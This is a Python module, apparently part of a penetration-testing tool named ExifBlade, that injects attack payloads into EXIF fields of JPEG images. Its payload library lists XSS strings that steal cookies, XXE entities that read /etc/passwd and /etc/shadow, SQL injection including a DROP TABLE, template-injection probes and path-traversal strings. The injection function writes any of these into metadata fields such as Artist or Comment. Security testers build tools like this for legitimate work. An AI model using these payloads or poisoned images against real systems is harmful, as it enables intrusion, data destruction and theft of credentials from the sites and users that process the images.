"""
ExifBlade - Injector Module
Injects payloads into metadata fields of image files
"""

import os
import shutil
from pathlib import Path
from typing import List, Tuple, Optional, Any

from ..models import InjectionResult

# ─── Payload Library ─────────────────────────────────────────────────────────

PAYLOADS = {
    "xss": [
        '<script>alert(document.cookie)</script>',
        '"><img src=x onerror=alert(1)>',
        "javascript:alert(document.domain)",
        '<svg onload=alert(1)>',
    ],
    "xxe": [
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/shadow">]>',
    ],
    "sqli": [
        "' OR '1'='1",
        "' UNION SELECT null,username,password FROM users--",
        "1; DROP TABLE users--",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
    ],
    "lfi": [
        "../../../../etc/passwd",
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "/proc/self/environ",
    ],
}


def to_rational(value):
    """Convert float to EXIF rational tuple"""
    d = int(value)
    m = int((value - d) * 60)
    s = int(((value - d) * 60 - m) * 60 * 100)
    return [(d, 1), (m, 1), (s, 100)]


def inject_metadata(
    file_path: str, 
    payload: str, 
    field: str = "Comment", 
    out: Optional[str] = None
) -> InjectionResult:
    """Inject a payload into a specific EXIF field."""
    import piexif
    from PIL import Image

    target_out = out or file_path
    ext = Path(file_path).suffix.lower()

    if ext not in [".jpg", ".jpeg"]:
        return InjectionResult(False, file_path, field, payload, "Only JPG/JPEG is currently supported for direct injection.")

    try:
        img = Image.open(file_path)
        try:
            exif_dict = piexif.load(file_path)
        except:
            exif_dict = {"0th": {}, "Exif": {}, "GPS": {}, "1st": {}}

        payload_bytes = payload.encode("utf-8")
        
        field_map = {
            "Comment":      (piexif.ExifIFD.UserComment, "Exif"),
            "Artist":       (piexif.ImageIFD.Artist, "0th"),
            "Copyright":    (piexif.ImageIFD.Copyright, "0th"),
            "Software":     (piexif.ImageIFD.Software, "0th"),
            "Make":         (piexif.ImageIFD.Make, "0th"),
            "Model":        (piexif.ImageIFD.Model, "0th"),
            "Description":  (piexif.ImageIFD.ImageDescription, "0th"),
        }

        if field in field_map:
            tag_id, ifd = field_map[field]
            if field == "Comment":
                exif_dict[ifd][tag_id] = b"ASCII\x00\x00\x00" + payload_bytes
            else:
                exif_dict[ifd][tag_id] = payload_bytes
        else:
            return InjectionResult(False, file_path, field, payload, f"Unsupported field: {field}")

        exif_bytes = piexif.dump(exif_dict)
        img.save(target_out, exif=exif_bytes)
        
        return InjectionResult(True, target_out, field, payload)

    except Exception as e:
        return InjectionResult(False, file_path, field, payload, str(e))
